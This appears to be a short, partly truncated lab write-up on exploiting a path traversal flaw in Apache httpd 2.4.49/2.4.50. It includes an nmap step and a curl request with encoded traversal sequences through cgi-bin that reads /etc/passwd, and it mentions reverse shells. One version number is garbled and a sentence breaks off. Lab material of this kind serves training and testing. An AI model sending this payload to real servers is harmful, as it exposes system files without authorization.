
https://archive.apache.org/dist/httpd/httpd-2.4.50.tar.gz


## Box Setup

Either 2.4.5 or 2.4.49 will be installed, the attack is the same but the actual steps needed changes slightly in regards to which version is installed.

Th


## Attack Performance:

The way this attack works is that a remote attacker can utilize a web request and create a file in the tmp directory for example and then will be able to create a reverse shell, or output files.


First the attacker can Nmap scan to ensure that the target is of the correct version. This can be done with the following command:

`nmap [ip]` 

Next a curl command will have to be crafted, as follows:

`curl -v http://[ip]:[port]/cgi-bin//cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd`  
